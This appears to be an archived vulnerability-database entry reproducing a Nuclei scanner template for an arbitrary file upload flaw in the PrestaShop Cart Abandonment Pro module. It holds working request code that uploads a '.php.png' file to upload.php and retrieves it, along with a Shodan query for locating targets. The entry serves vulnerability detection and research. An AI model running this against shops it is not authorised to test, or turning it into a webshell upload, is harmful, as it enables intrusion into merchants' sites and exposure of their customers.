---
title: 'prestashop-cartabandonmentpro-file-upload: Prestashop Cart Abandonment Pro File Upload'
cve: ''
severity: 高危
type: ''
vendor: apollotheme
product: prestashop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/prestashop/prestashop-cartabandonmentpro-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/DVvTKzzOJXbTbLCKdPdJclBiQNEJ_b2V4BlVaqgGw67BG17RKuWr0aejiHeUA0LoBKxKIo7xMYzvWXOUxKNfZGjOGoDUUuwfgp8dHHl_Dd1BJkO9NYtKJQE
references:
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.3
- https://hybrid-analysis.com/sample/dec8e3183920ad76210aa23407b2597e6cc196f5c5c1f45ffb71cd4bb29bfcc0/6643aae92a50622575023fb3
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.8.6
- https://addons.prestashop.com/en/remarketing-shopping-cart-abandonment/16535-abandoned-cart-reminder-pro.html
- https://forum.prestashop.com/topic/544287-security-update-abandoned-cart-reminder-pro-module/
- https://help-center.prestashop.com/hc/en-us/articles/22138655282834--Abandoned-Cart-Recovery-Pro
---

# prestashop-cartabandonmentpro-file-upload: Prestashop Cart Abandonment Pro File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DVvTKzzOJXbTbLCKdPdJclBiQNEJ_b2V4BlVaqgGw67BG17RKuWr0aejiHeUA0LoBKxKIo7xMYzvWXOUxKNfZGjOGoDUUuwfgp8dHHl_Dd1BJkO9NYtKJQE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：prestashop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: prestashop-cartabandonmentpro-file-upload

info:
  name: Prestashop Cart Abandonment Pro File Upload
  author: MaStErChO
  severity: critical
  reference:
    - https://www.openservis.cz/prestashop-blog/nejcastejsi-utoky-v-roce-2023-seznam-deravych-modulu-nemate-nejaky-z-nich-na-e-shopu-i-vy/
    - https://dh42.com/blog/prestashop-security/
  classification:
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 2
    framework: prestashop
    shodan-query: "http.component:\"prestashop\""
    product: ap_pagebuilder
    vendor: apollotheme
  tags: intrusive,file-upload,cartabandonmentpro,prestashop,vuln

flow: http(1) && http(2)

variables:
  filename: '{{rand_base(7, "abc")}}'
  string: '{{rand_base(7, "abc")}}'

http:
  - raw:
      - |
        POST /modules/{{paths}}/upload.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=xYzZY

        --xYzZY
        Content-Disposition: form-data; name="image"; filename="{{filename}}.php.png"
        Content-Type: image/png

        <html>
        <!-- {{string}} -->
        </html>

        --xYzZY--

    payloads:
      paths:
        - 'cartabandonmentpro'
        - 'cartabandonmentproOld'
        - 'cartabandonmentpro_Old'
        - 'cartabandonmentpro2'
        - 'pscartabandonmentpro'

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type, "text/html")'
          - 'contains(body, "{{filename}}.php.png")'
          - 'status_code == 200'
        condition: and
        internal: true

    extractors:
      - type: regex
        name: matched_path
        part: request
        internal: true
        regex:
          - '\/modules\/([^\/]+)\/'

  - raw:
      - |
        GET {{matched_path}}uploads/{{filename}}.php.png HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type, "image/png")'
          - 'contains(body, "{{string}}")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100bd7b7673528eaa005f35f422f2c0776d1337665e18ba8479ffecfb8a045b5940022100e6971cc98aad2611bc1cc5f2e3c1fa0df5c58682d4582b0bb7dc542317b7e440:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_prestashop-cartabandonmentpro-file-upload-prestashop-cart-abandonment-pro-file-upload.yaml`](../../pocs/2025/2025_prestashop-cartabandonmentpro-file-upload-prestashop-cart-abandonment-pro-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/prestashop/prestashop-cartabandonmentpro-file-upload.yaml
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.3
- https://hybrid-analysis.com/sample/dec8e3183920ad76210aa23407b2597e6cc196f5c5c1f45ffb71cd4bb29bfcc0/6643aae92a50622575023fb3
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.8.6
- https://addons.prestashop.com/en/remarketing-shopping-cart-abandonment/16535-abandoned-cart-reminder-pro.html
- https://forum.prestashop.com/topic/544287-security-update-abandoned-cart-reminder-pro-module/
- https://help-center.prestashop.com/hc/en-us/articles/22138655282834--Abandoned-Cart-Recovery-Pro
